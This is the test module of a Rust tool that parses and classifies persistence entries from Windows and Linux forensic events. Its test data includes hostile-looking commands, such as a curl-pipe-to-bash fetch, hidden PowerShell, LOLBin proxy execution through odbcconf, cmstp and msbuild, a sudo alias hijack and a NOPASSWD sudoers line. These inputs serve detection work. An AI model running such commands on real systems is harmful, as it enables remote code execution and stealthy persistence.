        // (as a value of no key gives it: a folder, with spaces and no file)
        let folder = ids("C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{87759A9A-A38C-48E7-BC44-8CA3197BA45A}");
        assert!(!folder.contains(&"H3002"), "{folder:?}");
        // a program whose name ends where the folder's first space is, is that program
        let cut = ids("C:\\ProgramData\\Microsoft\\Windows.exe Defender\\Definition Updates\\x");
        assert!(cut.contains(&"H3002"), "{cut:?}");
        let beside = ids("C:\\ProgramData\\Microsoft\\Windows Defender Updates\\MpCmdRun.exe");
        assert!(beside.contains(&"H1015") && beside.contains(&"H3002"), "{beside:?}");
    }

    #[test]
    fn windows_families() {
        assert_eq!(windows_family("c:\\windows\\system32\\svchost.exe"), DirFamily::System32);
        assert_eq!(windows_family("c:\\windows\\system32\\tasks\\x.exe"), DirFamily::WindowsWritable);
        assert_eq!(windows_family("c:\\windows\\temp\\x.exe"), DirFamily::WindowsWritable);
        assert_eq!(windows_family("c:\\windows\\explorer.exe"), DirFamily::WindowsDir);
        assert_eq!(windows_family("c:\\program files (x86)\\a\\b.exe"), DirFamily::ProgramFiles);
        assert_eq!(windows_family("c:\\programdata\\a\\b.exe"), DirFamily::ProgramData);
        assert_eq!(windows_family("c:\\users\\bob\\appdata\\roaming\\x.exe"), DirFamily::UserAppData);
        assert_eq!(windows_family("c:\\users\\bob\\appdata\\local\\temp\\x.exe"), DirFamily::Temp);
        assert_eq!(windows_family("c:\\users\\bob\\appdata\\local\\x\\x.exe"), DirFamily::UserLocalAppData);
        assert_eq!(windows_family("c:\\users\\bob\\downloads\\x.exe"), DirFamily::UserProfile);
        assert_eq!(windows_family("c:\\users\\public\\x.exe"), DirFamily::Public);
        assert_eq!(windows_family("c:\\$recycle.bin\\s-1-5-21-1\\x.exe"), DirFamily::Recycle);
        assert_eq!(windows_family("c:\\x.exe"), DirFamily::DriveRoot);
        assert_eq!(windows_family("d:\\tools\\x.exe"), DirFamily::Other);
        assert_eq!(windows_family("\\\\srv\\share\\x.exe"), DirFamily::Unc);
        assert_eq!(windows_family("x.exe"), DirFamily::Bare);
        assert_eq!(windows_family(""), DirFamily::Bare);
    }

    #[test]
    fn windows_expansion() {
        assert_eq!(expand_windows_path("%SystemRoot%\\System32\\x.dll"), "c:\\windows\\system32\\x.dll");
        assert_eq!(expand_windows_path("\\SystemRoot\\System32\\drivers\\x.sys"), "c:\\windows\\system32\\drivers\\x.sys");
        assert_eq!(expand_windows_path("\\??\\C:\\Windows\\x.exe"), "c:\\windows\\x.exe");
        assert_eq!(expand_windows_path("%APPDATA%\\x.exe"), "c:\\users\\<user>\\appdata\\roaming\\x.exe");
        assert_eq!(expand_windows_path("\"%TEMP%\\x.exe\""), "c:\\users\\<user>\\appdata\\local\\temp\\x.exe");
        assert_eq!(expand_windows_path("system32\\x.dll"), "c:\\windows\\system32\\x.dll");
    }

    #[test]
    fn windows_image_extraction() {
        let e = extract_windows("\"C:\\Program Files\\App\\app.exe\" /silent");
        assert_eq!(e.image, "c:\\program files\\app\\app.exe");
        assert!(e.launcher.is_empty());
        let e = extract_windows("C:\\Windows\\system32\\svchost.exe -k netsvcs -p");
        assert_eq!(e.image, "c:\\windows\\system32\\svchost.exe");
        let e = extract_windows("rundll32.exe C:\\Users\\bob\\AppData\\Roaming\\evil.dll,Start");
        assert_eq!(e.launcher, "rundll32.exe");
        assert_eq!(e.image, "c:\\users\\bob\\appdata\\roaming\\evil.dll");
        let e = extract_windows("cmd /c start \"\" \"C:\\ProgramData\\u.exe\" -x");
        assert_eq!(e.launcher, "cmd");
        assert_eq!(e.image, "c:\\programdata\\u.exe");
        let e = extract_windows("powershell -nop -w hidden -f C:\\Users\\Public\\a.ps1");
        assert_eq!(e.image, "c:\\users\\public\\a.ps1");
        let e = extract_windows("powershell -enc AAAA");
        assert_eq!(e.image, "powershell");
        assert_eq!(e.launcher, "powershell");
        let e = extract_windows("%ProgramFiles%\\Windows Mail\\wab.exe /thfirstsetup");
        assert_eq!(e.image, "c:\\program files\\windows mail\\wab.exe");
        let e = extract_windows("");
        assert_eq!(e.image, "");
    }

    /// After `cmd /c`, the first word that is neither a switch nor a launcher is
    /// the command: what `del`, `net`, `echo` or `findstr` are given is data.
    #[test]
    fn the_arguments_of_a_command_of_cmd_are_not_the_image() {
        for cmd in [
            r"cmd /c del /q C:\Windows\Temp\*.tmp",
            r"cmd /c net use Z: \\srv\share",
            r"cmd /c echo %date% >> C:\logs\boot.log",
            r#"cmd /c "del /q C:\Windows\Temp\*.tmp""#,
            r"cmd /c findstr /r ERROR C:\logs\a.log",
            r"cmd /q /c @echo off",
        ] {
            let e = extract_windows(cmd);
            assert_eq!((e.launcher.as_str(), e.image.as_str()), ("cmd", "cmd"), "{cmd}");
        }
        // the next command of the line is read
        let e = extract_windows(r"cmd /c copy \\srv\s\a.exe C:\Users\Public\a.exe & C:\Users\Public\a.exe");
        assert_eq!(e.image, r"c:\users\public\a.exe");
        let e = extract_windows(r"cmd /c cd /d C:\jobs && run.bat");
        assert_eq!(e.image, "run.bat");
        let e = extract_windows(r#"cmd /c "ping -n 30 127.0.0.1 >nul & C:\ProgramData\u.exe""#);
        assert_eq!(e.image, r"c:\programdata\u.exe");
        // a program, a launcher and a quoted path are read as they were
        assert_eq!(extract_windows(r"cmd /c C:\Users\Public\run.bat").image, r"c:\users\public\run.bat");
        assert_eq!(extract_windows(r#"cmd /c "C:\Program Files\App\a b.exe" /x"#).image, r"c:\program files\app\a b.exe");
        assert_eq!(extract_windows(r"cmd /c start /min powershell -w 1 -f C:\Users\Public\a.ps1").image, r"c:\users\public\a.ps1");
        // outside `cmd` a word is not one of its commands
        assert_eq!(extract_windows(r"wscript.exe //B C:\Scripts\del.vbs").image, r"c:\scripts\del.vbs");
    }

    /// The binaries that run a file they are given are launchers under either
    /// name, and what they are given is found where each of them takes it.
    #[test]
    fn a_proxy_binary_names_the_file_it_runs() {
        for (cmd, launcher, image) in [
            (r"odbcconf.exe /a {REGSVR C:\ProgramData\x.dll}", "odbcconf.exe", r"c:\programdata\x.dll"),
            (r#"odbcconf.exe /S /A {REGSVR "C:\Users\Public\o.dll"}"#, "odbcconf.exe", r"c:\users\public\o.dll"),
            (r"cmstp.exe /ni /s C:\Users\Public\c.inf", "cmstp.exe", r"c:\users\public\c.inf"),
            (r"pcalua.exe -a C:\Users\Public\Documents\payload.exe", "pcalua.exe", r"c:\users\public\documents\payload.exe"),
            (r"msxsl C:\ProgramData\a.xml C:\ProgramData\b.xsl", "msxsl", r"c:\programdata\a.xml"),
            (r"installutil /U C:\ProgramData\a.dll", "installutil", r"c:\programdata\a.dll"),
            (r"regasm C:\ProgramData\a.dll", "regasm", r"c:\programdata\a.dll"),
            (r"regsvcs C:\ProgramData\a.dll", "regsvcs", r"c:\programdata\a.dll"),
            (r"msbuild C:\ProgramData\build.xml", "msbuild", r"c:\programdata\build.xml"),
            (r#"forfiles /p c:\windows\system32 /m notepad.exe /c "C:\Users\Public\Music\run.exe""#, "forfiles", r"c:\users\public\music\run.exe"),
            (r#"forfiles.exe /p C:\Windows /m win.ini /c "cmd /c C:\ProgramData\s.bat""#, "forfiles.exe", r"c:\programdata\s.bat"),
            (r"ftp -s:C:\ProgramData\f.txt", "ftp", r"c:\programdata\f.txt"),
        ] {
            let e = extract_windows(cmd);
            assert_eq!((e.launcher.as_str(), e.image.as_str()), (launcher, image), "{cmd}");
        }
    }

    #[test]
    fn the_short_names_of_the_program_folders_are_read_by_their_long_names() {
        assert_eq!(long_program_folders(r"c:\progra~1\vendor\a.exe"), r"c:\program files\vendor\a.exe");
        assert_eq!(long_program_folders(r"c:\progra~2\micros~1\office14\grooveex.dll"), r"c:\program files (x86)\micros~1\office14\grooveex.dll");
        assert_eq!(long_program_folders(r"D:\PROGRA~3\Vendor\a.exe"), r"D:\programdata\Vendor\a.exe");
        assert_eq!(long_program_folders(r"c:\progra~2"), r"c:\program files (x86)");
        for other in [r"c:\users\bob\progra~2\x.dll", r"progra~1\x.exe", r"\\srv\progra~1\x.exe", r"c:\progra~4\x.exe", r"c:\program files\x.exe", "x.exe", ""] {
            assert_eq!(long_program_folders(other), other);
        }
        let event = |cmd: &str| Event { artifact: "windows:persistence:shell_extension___bho".into(), commandline: Some(cmd.into()), ..Default::default() };
        let r = normalize(0, &event(r"{99FD978C-D287-4F50-827F-B2C658EDA8E7} -> C:\PROGRA~2\MICROS~1\Office14\GROOVEEX.DLL"));
        assert_eq!((r.family, r.image_name.as_str()), (DirFamily::ProgramFiles, "grooveex.dll"), "{}", r.image);
        assert_eq!(normalize(0, &event(r"C:\PROGRA~3\Vendor\x.dll")).family, DirFamily::ProgramData);
    }

    #[test]
    fn linux_command_formats() {
        assert_eq!(linux_command_of("Systemd Unit: evil.service (Desc: Evil, Exec: /tmp/x.sh --daemon)"), "/tmp/x.sh --daemon");
        assert_eq!(linux_command_of("System Cron: /usr/bin/x -a (File: /etc/crontab)"), "/usr/bin/x -a");
        assert_eq!(linux_command_of("User Cron * * * * *: /tmp/b.sh"), "/tmp/b.sh");
        assert_eq!(linux_command_of("User Cron: @reboot /tmp/b.sh"), "@reboot /tmp/b.sh");
        assert_eq!(
            linux_command_of("Anacron [cron.daily] (Period: 1d, Delay: 5m): run-parts --report /etc/cron.daily"),
            "run-parts --report /etc/cron.daily"
        );
        assert_eq!(linux_command_of("Systemd Timer: x.timer -> x.service (OnCalendar=daily)"), "x.service");
        assert_eq!(linux_command_of("XDG Autostart: a.desktop (A) -> /home/u/.local/a"), "/home/u/.local/a");
        assert_eq!(linux_command_of("Modprobe Install Hook [/etc/modprobe.d/x.conf line 1]: install usb /tmp/x.sh"), "/tmp/x.sh");
        assert_eq!(linux_command_of("Udev [/etc/udev/rules.d/x.rules line 1]: ACTION==\"add\", RUN+=\"/tmp/x.sh\""), "/tmp/x.sh");
        assert_eq!(linux_command_of("Preloaded Dynamic Library: /lib/x.so"), "/lib/x.so");
        assert_eq!(linux_command_of("Kernel Auto-load Module: evil (File: /etc/modules)"), "evil");
        assert_eq!(linux_command_of("rc.local [line 3]: /opt/x &"), "/opt/x &");
        assert_eq!(linux_command_of("/home/u/.bashrc [line 9]: alias sudo='/tmp/s'"), "alias sudo='/tmp/s'");
        assert_eq!(linux_command_of("Sudoers [/etc/sudoers line 2]: bob ALL=(ALL) NOPASSWD: ALL"), "bob ALL=(ALL) NOPASSWD: ALL");
    }

    #[test]
    fn linux_extraction() {
        let e = extract_linux("/bin/sh -c \"curl -s http://x/a | bash\"");
        assert_eq!(e.launcher, "sh");
        assert_eq!(e.image, "curl");
        let e = extract_linux("cd / && run-parts --report /etc/cron.hourly");
        assert_eq!(e.image, "run-parts");
        let e = extract_linux("-/usr/bin/sshd -D");
        assert_eq!(e.image, "/usr/bin/sshd");
        let e = extract_linux("HOME=/root nohup /opt/x/agent &");
        assert_eq!(e.launcher, "nohup");
        assert_eq!(e.image, "/opt/x/agent");
        let e = extract_linux("bash /tmp/.x/run.sh");
        assert_eq!(e.image, "/tmp/.x/run.sh");
        let e = extract_linux("/bin/sh -c");
        assert_eq!(e.image, "/bin/sh");
    }

    #[test]
    fn linux_families() {
        assert_eq!(linux_family("/usr/bin/x"), DirFamily::UsrBin);
        assert_eq!(linux_family("/usr/lib/systemd/x"), DirFamily::UsrLib);
        assert_eq!(linux_family("/tmp/x"), DirFamily::Tmp);
        assert_eq!(linux_family("/dev/shm/x"), DirFamily::DevShm);
        assert_eq!(linux_family("/home/u/.config/x/run"), DirFamily::Hidden);
        assert_eq!(linux_family("/home/u/bin/run"), DirFamily::Home);
        assert_eq!(linux_family("/root/x"), DirFamily::RootHome);
        assert_eq!(linux_family("/opt/x/y"), DirFamily::Opt);
        assert_eq!(linux_family("/etc/cron.daily/x"), DirFamily::Etc);
        assert_eq!(linux_family("/usr/local/bin/x"), DirFamily::UsrLocal);
        assert_eq!(linux_family("run-parts"), DirFamily::Bare);
        assert_eq!(linux_family("./x"), DirFamily::Other);
        assert_eq!(linux_family("/usr/bin/../x"), DirFamily::Other);
        assert_eq!(linux_family("/usr/bin/../../tmp/x"), DirFamily::Other);
        assert_eq!(windows_family("c:\\windows\\system32\\..\\..\\programdata\\x.exe"), DirFamily::Other);
        // a profile name whose lowercase is longer or shorter in bytes does not panic
        for cmd in ["C:\\Users\\\u{130}brahim\\app.exe -x", "C:\\\u{212A}.exe", "\u{130}\u{130}\u{130}.exe a b", "C:\\Users\\\u{1E9E}\\x.dll,Entry"] {
            let (first, rest) = first_token_windows(cmd);
            assert!(cmd.starts_with(&first), "{cmd}: {first}");
            assert_eq!(format!("{first}{rest}"), cmd.trim_start());
        }
    }

    #[test]
    fn name_classes() {
        assert_eq!(classify_name("svchost.exe"), NameClass::Alpha);
        assert_eq!(classify_name("ie4uinit.exe"), NameClass::AlphaDigits);
        assert_eq!(classify_name("a8f3k2q1.exe"), NameClass::DigitHeavy);
        assert_eq!(classify_name("deadbeef01.exe"), NameClass::HexLike);
        assert_eq!(classify_name("x.exe"), NameClass::Tiny);
        assert_eq!(classify_name("ab"), NameClass::Tiny);
        assert_eq!(classify_name("ñandú.exe"), NameClass::Odd);
        assert_eq!(classify_name(""), NameClass::Empty);
        assert_eq!(classify_name("Google Update.exe"), NameClass::Alpha);
        assert_eq!(classify_name("0anacron"), NameClass::AlphaDigits);
    }

    #[test]
    fn versions_are_masked_and_a_bare_task_path_runs_nothing() {
        assert_eq!(
            canonical(Os::Windows, "windows_service", r"c:\programdata\microsoft\windows defender\platform\4.18.26100.4-0\msmpeng.exe"),
            r"windows_service|c:\programdata\microsoft\windows defender\platform\<ver>\msmpeng.exe"
        );
        assert_eq!(canonical(Os::Windows, "x", r"c:\a\16.0\b.dll v2"), r"x|c:\a\<ver>\b.dll v2");
        assert_eq!(canonical(Os::Windows, "x", r"c:\a\v4.0.30319\b.dll"), r"x|c:\a\v4.0.30319\b.dll", "a leading letter is a name, not a version");
        let e = crate::event::Event {
            timestamp: String::new(),
            computer: "H".into(),
            artifact: "windows:persistence:scheduled_task".into(),
            event_id: 0,
            pid: 0,
            subject_username: String::new(),
            target_username: String::new(),
            processname: String::new(),
            commandline: Some(r"\Microsoft\Windows\Workplace Join\Automatic-Device-Join".into()),
            source_file: String::new(),
            ..Default::default()
        };
        let r = normalize(0, &e);
        assert!(r.image.is_empty() && r.command.is_empty(), "{r:?}");
        assert_eq!(r.family, DirFamily::Bare);
        assert_eq!(r.canon, r"scheduled_task|\microsoft\windows\workplace join\automatic-device-join");
    }

    #[test]
    fn canonical_masks() {
        let c = canonical(Os::Windows, "registry_run_key", "c:\\users\\bob\\appdata\\roaming\\x.exe {12345678-1234-1234-1234-123456789abc}");
        assert_eq!(c, "registry_run_key|c:\\users\\<user>\\appdata\\roaming\\x.exe <guid>");
        let c = canonical(Os::Windows, "t", "d:\\x\\y.exe s-1-5-21-111-222-333-1001");
        assert_eq!(c, "t|c:\\x\\y.exe <sid>");
        let c = canonical(Os::Linux, "cron:user_spool", "/home/alice/.x/run.sh");
        assert_eq!(c, "cron:user_spool|/home/<user>/.x/run.sh");
    }

    #[test]
    fn timestamps() {
        assert!(parse_timestamp("2026-10-28 12:00:00.000").is_some());
        assert!(parse_timestamp("2026-10-28 12:00:00").is_some());
        assert!(parse_timestamp("2026-10-28T12:00:00Z").is_some());
        assert!(parse_timestamp("").is_none());
        assert!(parse_timestamp("1970-01-01 00:00:00.000").is_none());
        assert!(parse_timestamp("yesterday").is_none());
    }

    fn ev(artifact: &str, cmd: &str) -> Event {
        Event {
            timestamp: "2026-10-28 12:00:00.000".into(),
            computer: "WS01".into(),
            artifact: artifact.into(),
            event_id: 0,
            pid: 0,
            subject_username: "User".into(),
            target_username: "User".into(),
            processname: String::new(),
            commandline: Some(cmd.into()),
            source_file: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run".into(),
            ..Default::default()
        }
    }

    #[test]
    fn normalize_windows_row() {
        let r = normalize(3, &ev("windows:persistence:registry_run_key", "\"C:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe\" -s"));
        assert_eq!(r.index, 3);
        assert_eq!(r.os, Os::Windows);
        assert_eq!(r.technique, "registry_run_key");
        assert_eq!(r.family, DirFamily::Temp);
        assert_eq!(r.image_name, "upd.exe");
        assert_eq!(r.image_ext, ".exe");
        assert_eq!(r.name_class, NameClass::Alpha);
        assert!(r.ts.is_some());
    }

    #[test]
    fn normalize_linux_row() {
        let mut e = ev("linux:cron:system_job", "System Cron: /bin/bash -c '/dev/shm/.k/run' (File: /etc/cron.d/x)");
        e.source_file = "crond".into();
        let r = normalize(0, &e);
        assert_eq!(r.os, Os::Linux);
        assert_eq!(r.technique, "cron:system_job");
        assert_eq!(r.command, "/bin/bash -c '/dev/shm/.k/run'");
        assert_eq!(r.launcher, "bash");
        assert_eq!(r.image, "/dev/shm/.k/run");
        assert_eq!(r.family, DirFamily::DevShm);
    }
}
